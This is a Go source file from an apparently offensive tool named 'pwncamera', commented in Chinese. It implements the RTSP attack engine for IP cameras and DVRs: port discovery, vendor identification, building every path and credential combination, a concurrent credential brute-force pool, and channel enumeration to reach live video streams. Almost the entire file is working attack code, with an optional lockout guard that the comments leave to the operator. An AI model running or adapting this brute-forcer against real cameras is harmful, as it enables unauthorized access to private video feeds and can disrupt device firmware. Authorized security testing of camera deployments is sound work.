// rtsp_engine.go 是 RTSP 侧的编排层：端口发现 → 厂商识别 → 路径与
// 凭据组合 → 并发探测 → 通道枚举。
//
// 每一层都尽量保持「纯函数 + 显式依赖」，因为这里的组合数很容易
// 失控（460 厂商 × 数十凭据 × 数十路径），把规模计算与执行分开，
// 才能在跑之前就把「这次要发多少请求」告诉用户。
package functions

import (
	"context"
	"fmt"
	"strings"
	"sync"
	"time"

	"github.com/ctkqiang/pwncamera/internal/constants"
	"github.com/ctkqiang/pwncamera/internal/model"
	"github.com/ctkqiang/pwncamera/internal/network/common"
	"github.com/ctkqiang/pwncamera/internal/network/rtsp"
	"github.com/ctkqiang/pwncamera/internal/storage"
	"github.com/ctkqiang/pwncamera/internal/utilities"
)

// prioritizeRtspPorts 把事实标准端口提前，其余保持知识库顺序。
func prioritizeRtspPorts(ports []int) []int {
	seen := make(map[int]bool, len(ports))
	ordered := make([]int, 0, len(ports))

	for _, port := range constants.RTSP_PRIORITY_PORTS {
		for _, candidate := range ports {
			if candidate == port && !seen[candidate] {
				seen[candidate] = true
				ordered = append(ordered, candidate)
			}
		}
	}

	for _, port := range ports {
		if seen[port] {
			continue
		}

		seen[port] = true
		ordered = append(ordered, port)
	}

	return ordered
}

// ResolveRtspPorts 按三级优先顺序确认 RTSP 端口：
// 用户指定 → ONVIF 提取 → 知识库通用端口。
//
// 一旦在早期阶段命中就直接返回：继续扫 60 个端口对使用者没有额外
// 价值，只会在「已找到服务」的状态上浪费时间。
func ResolveRtspPorts(ctx context.Context, host string, kb model.RtspKnowledgeBase, preferredPort int, onvifStreams []string, timeout time.Duration) []int {
	tested := make(map[int]bool, 8)
	valid := make([]int, 0, 2)

	if preferredPort > 0 {
		utilities.Note("优先测试用户指定端口 %s:%d", host, preferredPort)
		tested[preferredPort] = true

		if rtsp.IsPort(ctx, host, preferredPort, timeout) {
			utilities.Note("%s:%d 有 RTSP 应答", host, preferredPort)
			return []int{preferredPort}
		}

		utilities.Warn("%s:%d 未回应 RTSP，改为测试通用端口", host, preferredPort)
	}

	// ONVIF 给出的流地址里已经带了端口，比盲扫知识库精确得多。
	onvifPorts := make([]int, 0, 2)
	for _, stream := range onvifStreams {
		port := rtsp.Port(stream)

		duplicated := false
		for _, existing := range onvifPorts {
			if existing == port {
				duplicated = true
				break
			}
		}

		if !duplicated {
			onvifPorts = append(onvifPorts, port)
		}
	}

	if len(onvifPorts) > 0 {
		utilities.Note("测试 ONVIF 流地址里的端口：%s", joinInts(onvifPorts))

		for _, port := range onvifPorts {
			if tested[port] {
				continue
			}

			tested[port] = true

			if rtsp.IsPort(ctx, host, port, timeout) {
				utilities.Note("%s:%d 有 RTSP 应答", host, port)
				valid = append(valid, port)
			}
		}

		if len(valid) > 0 {
			return valid
		}
	}

	utilities.Note("回退到知识库端口表（事实标准端口优先）")

	utilities.StartProgress("检测 RTSP 端口...")
	defer utilities.StopProgress()

	for _, port := range prioritizeRtspPorts(kb.Ports) {
		if tested[port] {
			continue
		}

		utilities.UpdateProgress(len(tested), len(kb.Ports), fmt.Sprintf("检测 %s:%d 是否支持 RTSP", host, port))

		if rtsp.IsPort(ctx, host, port, timeout) {
			utilities.Note("%s:%d 有 RTSP 应答", host, port)
			valid = append(valid, port)

			// 首个命中即停：一个可用端口已经够后续爆破与录像用。
			break
		}

		tested[port] = true

		select {
		case <-ctx.Done():
			return valid
		default:
		}
	}

	utilities.StopProgress()

	if len(valid) == 0 {
		utilities.Warn("未发现支持 RTSP 的端口")
	}

	return valid
}

// ExpandPath 展开 {channel} 模板为具体候选。四个初始通道号来自现场
// 经验：DVR/NVR 的主码流通常落在 1、2 与 101、102。
func ExpandPath(path string) []string {
	if !strings.Contains(path, "{channel}") {
		return []string{path}
	}

	expanded := make([]string, 0, len(constants.RTSP_CHANNEL_PROBES))
	for _, channel := range constants.RTSP_CHANNEL_PROBES {
		expanded = append(expanded, strings.ReplaceAll(path, "{channel}", fmt.Sprintf("%d", channel)))
	}

	return expanded
}

// IsMultiChannelPath 判断路径是否指向某个具体通道。
func IsMultiChannelPath(path string) bool {
	if strings.Contains(path, "{channel}") {
		return true
	}

	lowered := strings.ToLower(path)
	for _, marker := range []string{"chid=", "channel=", "cam=", "camera=", "trackid="} {
		if strings.Contains(lowered, marker) {
			return true
		}
	}

	return false
}

// BuildRtspPaths 决定本次要尝试的路径集合。
//
// 优先级：用户连接串 > ONVIF 流路径 > 厂商路径 >
// 穷举全部厂商路径 > 通用路径。穷举只在前一步全败且用户确认后触发。
func BuildRtspPaths(options *model.ScanOptions, kb model.RtspKnowledgeBase, vendor *model.RtspVendor, onvifStreams []string, exhaustive bool) []string {
	paths := make([]string, 0, 32)

	provided := ResolveConnectionStrings(options.ConnectionString)

	switch {
	case len(provided) > 0:
		paths = append(paths, provided...)

	case len(onvifStreams) > 0:
		for _, stream := range onvifStreams {
			paths = append(paths, rtsp.ParseURL(stream).Path)
		}

	case vendor != nil:
		paths = append(paths, storage.VendorPaths(vendor, options.Protocol)...)

	case exhaustive:
		paths = append(paths, storage.AllPaths(kb, options.Protocol)...)

	default:
		paths = append(paths, kb.CommonPaths...)
	}

	if options.MultiChannel {
		paths = augmentMultiChannelPaths(paths, kb, options.Protocol)
	}

	return uniqueStrings(paths)
}

// augmentMultiChannelPaths 在用户要求多通道时补齐通道型路径。
// 若当前集合里已经有通道路径，则不额外膨胀组合数。
func augmentMultiChannelPaths(paths []string, kb model.RtspKnowledgeBase, protocol string) []string {
	for _, path := range paths {
		if IsMultiChannelPath(path) {
			return prioritizePaths(paths, true)
		}
	}

	multiChannel := make([]string, 0, 16)
	for _, path := range storage.AllPaths(kb, protocol) {
		if IsMultiChannelPath(path) {
			multiChannel = append(multiChannel, path)
		}
	}

	return uniqueStrings(append(multiChannel, paths...))
}

// prioritizePaths 把多通道路径排到前面，其余保持原序。
func prioritizePaths(paths []string, preferMultiChannel bool) []string {
	unique := uniqueStrings(paths)
	if !preferMultiChannel {
		return unique
	}

	multiChannel := make([]string, 0, len(unique))
	regular := make([]string, 0, len(unique))

	for _, path := range unique {
		if IsMultiChannelPath(path) {
			multiChannel = append(multiChannel, path)
			continue
		}

		regular = append(regular, path)
	}

	return append(multiChannel, regular...)
}

// BuildRtspAttempts 生成探测组合。路径里的 {channel} 在此处展开，
// 让并发池看到的是可直接拨号的确定 URL。
func BuildRtspAttempts(host string, ports []int, paths []string, usernames []string, passwords []string, protocol string) []model.RtspAttempt {
	attempts := make([]model.RtspAttempt, 0, len(ports)*len(paths)*len(usernames)*len(passwords))

	if protocol == "" {
		protocol = "tcp"
	}

	for _, port := range ports {
		for _, path := range paths {
			for _, expanded := range ExpandPath(path) {
				for _, username := range usernames {
					for _, password := range passwords {
						attempts = append(attempts, model.RtspAttempt{
							Host:     host,
							Port:     port,
							Path:     expanded,
							Username: username,
							Password: password,
							Protocol: protocol,
							URL:      rtsp.BuildURL(host, port, expanded, username, password),
						})
					}
				}
			}
		}
	}

	return attempts
}

// PrioritizeOnvifAttempts 把「ONVIF 已验证过的凭据」排到最前：
// 同一台设备通常共用账号体系，这一条先把最可能的组合送进队列。
func PrioritizeOnvifAttempts(attempts []model.RtspAttempt, onvifAuth *model.OnvifAuth) []model.RtspAttempt {
	if onvifAuth == nil {
		return attempts
	}

	matching := make([]model.RtspAttempt, 0, len(attempts))
	rest := make([]model.RtspAttempt, 0, len(attempts))

	for _, attempt := range attempts {
		if attempt.Username == onvifAuth.Username && attempt.Password == onvifAuth.Password {
			matching = append(matching, attempt)
			continue
		}

		rest = append(rest, attempt)
	}

	return append(matching, rest...)
}

// ProbeAttempt 探测单条组合，必要时用 ffprobe 兜底。
func ProbeAttempt(ctx context.Context, attempt model.RtspAttempt, timeout time.Duration, ffprobeFallback bool) model.RtspProbeResult {
	result := rtsp.Probe(ctx, attempt.URL, timeout)

	if !ffprobeFallback {
		return result
	}

	// 仅当「带了凭据却仍失败」时才兜底：匿名失败说明设备根本
	// 不认这条路径，再调 ffprobe 也改变不了结论。
	hasCredentials := attempt.Username != "" || attempt.Password != ""

	if hasCredentials && !result.StreamAvailable && (result.StatusCode == 401 || result.Error != "") {
		return rtsp.ProbeWithFFprobe(ctx, attempt.URL, attempt.Protocol, timeout)
	}

	return result
}

// BruteForceResult 是一轮爆破的结论。
type BruteForceResult struct {
	Match *model.RtspAttempt
	Probe *model.RtspProbeResult
	Stats model.RtspBruteforceStats
	// LockoutReason 非空表示保护熔断被触发，本轮在命中之前就被中止。
	// 单独拎出来而不是塞进 Stats：它是「为什么停」而不是「试了几次」。
	LockoutReason string
}

// RunRtspBruteforce 用有界并发池跑完整个组合集，命中即取消余下任务。
//
// 取消用 context 而不是共享 bool：探测函数内部的阻塞读写都监听 ctx，
// 命中后能在一个轮询周期内真正停下，不必等正在飞行的请求全部超时。
//
// guard 是设备保护熔断器（nil 表示禁用）：429 / 连续超时会提前终止
// 整轮爆破并把原因带回给调用方。凭据爆破对固件的伤害远大于探测，
// 这一层保护必须由调用方按 --lockout-limit / --gentle 显式开启。
func RunRtspBruteforce(ctx context.Context, attempts []model.RtspAttempt, timeout time.Duration, threads int, ffprobeFallback bool, guard *common.LockoutGuard) BruteForceResult {
	result := BruteForceResult{}

	if len(attempts) == 0 {
		return result
	}

	threads = defaultThreads(threads)
	if threads > len(attempts) {
		threads = len(attempts)
	}

	searchContext, cancel := context.WithCancel(ctx)
	defer cancel()

	var (
		stateLock  sync.Mutex
		waitGroup  sync.WaitGroup
		throughput int
	)

	// stop 把「命中」与「熔断」两种终态统一成一次取消 + 退出原因记录。
	stop := func(reason string) {
		stateLock.Lock()
		if reason != "" && result.LockoutReason == "" {
			result.LockoutReason = reason
		}
		stateLock.Unlock()

		cancel()
	}

	tasks := make(chan model.RtspAttempt)
	waitGroup.Add(threads)

	for worker := 0; worker < threads; worker++ {
		go func() {
			defer waitGroup.Done()

			for attempt := range tasks {
				stateLock.Lock()
				terminal := result.Match != nil || result.LockoutReason != ""
				stateLock.Unlock()

				if terminal {
					return
				}

				probe := ProbeAttempt(searchContext, attempt, timeout, ffprobeFallback)

				// 熔断判定放在统计之前：设备已经限流时，继续累加
				// 「认证失败」只会把报告带偏，第一优先级是停下来。
				if guard != nil {
					if probe.Error != "" {
						if tripped, reason := guard.RecordError(probe.Error); tripped {
							stop(reason)
							return
						}
					} else if tripped, reason := guard.RecordStatus(probe.StatusCode); tripped {
						stop(reason)
						return
					}
				}

				stateLock.Lock()

				result.Stats.Attempted++
				throughput++

				switch {
				case probe.StreamAvailable && result.Match == nil:
					matchedAttempt := attempt
					matchedProbe := probe

					result.Match = &matchedAttempt
					result.Probe = &matchedProbe
					cancel()

				case probe.StatusCode == 401:
					result.Stats.AuthFailed++

				case probe.CredentialsValid && !probe.PathValid:
					result.Stats.InvalidPath++

				case probe.Error != "":
					result.Stats.Errors++
				}

				utilities.UpdateProgress(result.Stats.Attempted, len(attempts), "尝试 "+attempt.URL)
				stateLock.Unlock()
			}
		}()
	}

	utilities.StartProgress("准备 RTSP 爆破...")
	utilities.SetProgressStart()

	go func() {
		defer close(tasks)

		for _, attempt := range attempts {
			select {
			case <-searchContext.Done():
				return
			case tasks <- attempt:
			}
		}
	}()

	waitGroup.Wait()
	utilities.StopProgress()

	utilities.Note("爆破结束，共尝试 %d 次", result.Stats.Attempted)
	utilities.Note("统计：认证失败 %d · 路径无效 %d · 探测错误 %d",
		result.Stats.AuthFailed, result.Stats.InvalidPath, result.Stats.Errors)

	if result.LockoutReason != "" {
		utilities.Warn("已触发设备保护熔断：%s", result.LockoutReason)
		utilities.Info("可降低速率后重试：--rate 1/s 或 --gentle；--lockout-limit 0 关闭自动熔断")
	}

	return result
}

// ExtractChannelTemplate 从已通过验证的路径中抽出具通道模板。
// 返回 (模板, 当前通道号, 是否成功)。
func ExtractChannelTemplate(path string) (string, int, bool) {
	markers := []string{"chID=", "channel=", "cam=", "camera=", "trackID="}

	lowered := strings.ToLower(path)

	for _, marker := range markers {
		index := strings.Index(lowered, strings.ToLower(marker))
		if index < 0 {
			continue
		}

		valueStart := index + len(marker)
		valueEnd := valueStart
		for valueEnd < len(path) && path[valueEnd] >= '0' && path[valueEnd] <= '9' {
			valueEnd++
		}

		if valueEnd == valueStart {
			continue
		}

		channel := 0
		for _, digit := range path[valueStart:valueEnd] {
			channel = channel*10 + int(digit-'0')
		}

		template := path[:index] + path[index:valueStart] + "{channel}" + path[valueEnd:]
		return template, channel, true
	}

	return "", 0, false
}

// BuildChannelAttempt 用模板生成某通道的具体探测目标。
func BuildChannelAttempt(base model.RtspAttempt, template string, channel int) model.RtspAttempt {
	path := strings.ReplaceAll(template, "{channel}", fmt.Sprintf("%d", channel))

	return model.RtspAttempt{
		Host:     base.Host,
		Port:     base.Port,
		Path:     path,
		Username: base.Username,
		Password: base.Password,
		Protocol: base.Protocol,
		URL:      rtsp.BuildURL(base.Host, base.Port, path, base.Username, base.Password),
	}
}

// CheckChannelEnumeration 用哨兵通道号判断设备是否真的支持通道枚举。
//
// 动机：部分固件对任何通道号都返回 200（忽略标识符），盲目枚举会
// 得到一堆指向同一路流的「通道」，把报告污染成假阳性。
func CheckChannelEnumeration(ctx context.Context, base model.RtspAttempt, template string, initialChannel int, timeout time.Duration) bool {
	utilities.Info("检查目标是否真的支持 RTSP 通道枚举...")

	accepted := 0
	rejected := 0

	for _, channel := range constants.RTSP_SENTINEL_CHANNELS {
		if channel == initialChannel {
			continue
		}

		attempt := BuildChannelAttempt(base, template, channel)
		probe := ProbeAttempt(ctx, attempt, timeout, true)

		switch {
		case probe.StreamAvailable:
			accepted++

		case (probe.StatusCode == 400 || probe.StatusCode == 404) && probe.Error == "":
			rejected++
		}

		if accepted >= 2 {
			utilities.Warn("设备可能忽略通道标识符，枚举出的「通道」可能都是同一路流的别名")

			confirmed, err := utilities.Confirm("仍然继续通道枚举?", false)
			if err != nil {
				return false
			}

			return confirmed
		}
	}

	if rejected >= 2 && accepted == 0 {
		utilities.Info("目标看起来支持 RTSP 通道枚举")
		return true
	}

	utilities.Warn("无法确认通道枚举支持情况，继续使用现有枚举方式")
	return true
}

// DiscoverChannels 在已验证的路径上枚举通道。返回按通道号排序的清单。
//
// 枚举上界取 initial+63：DVR 常见 4/8/16 路，64 足够覆盖，
// 同时避免对忽略通道号的设备发出一串无用请求。
func DiscoverChannels(ctx context.Context, base model.RtspAttempt, timeout time.Duration) []model.RtspChannel {
	channels := make([]model.RtspChannel, 0, 8)
	channels = append(channels, model.RtspChannel{Channel: 1, Attempt: base})

	template, initialChannel, ok := ExtractChannelTemplate(base.Path)
	if !ok {
		return channels
	}

	channels = []model.RtspChannel{{Channel: initialChannel, Attempt: base}}

	if !CheckChannelEnumeration(ctx, base, template, initialChannel, timeout) {
		return channels
	}

	tested := map[int]bool{initialChannel: true}

	utilities.StartProgress("枚举 RTSP 通道...")
	defer utilities.StopProgress()

	for channel := 1; channel <= initialChannel+63; channel++ {
		if channel <= 0 || tested[channel] {
			continue
		}

		tested[channel] = true

		attempt := BuildChannelAttempt(base, template, channel)
		utilities.UpdateProgress(channel, initialChannel+63, fmt.Sprintf("尝试通道 %d: %s", channel, attempt.URL))

		probe := ProbeAttempt(ctx, attempt, timeout, true)
		if !probe.StreamAvailable {
			continue
		}

		channels = append(channels, model.RtspChannel{Channel: channel, Attempt: attempt})
	}

	utilities.StopProgress()

	sortChannels(channels)

	return channels
}

// sortChannels 按通道号排序，保持输出稳定。
func sortChannels(channels []model.RtspChannel) {
	for index := 1; index < len(channels); index++ {
		for inner := index; inner > 0 && channels[inner].Channel < channels[inner-1].Channel; inner-- {
			channels[inner], channels[inner-1] = channels[inner-1], channels[inner]
		}
	}
}

// joinInts 把端口切片拼成 "554, 8554"。
func joinInts(values []int) string {
	parts := make([]string, 0, len(values))
	for _, value := range values {
		parts = append(parts, fmt.Sprintf("%d", value))
	}

	return strings.Join(parts, ", ")
}
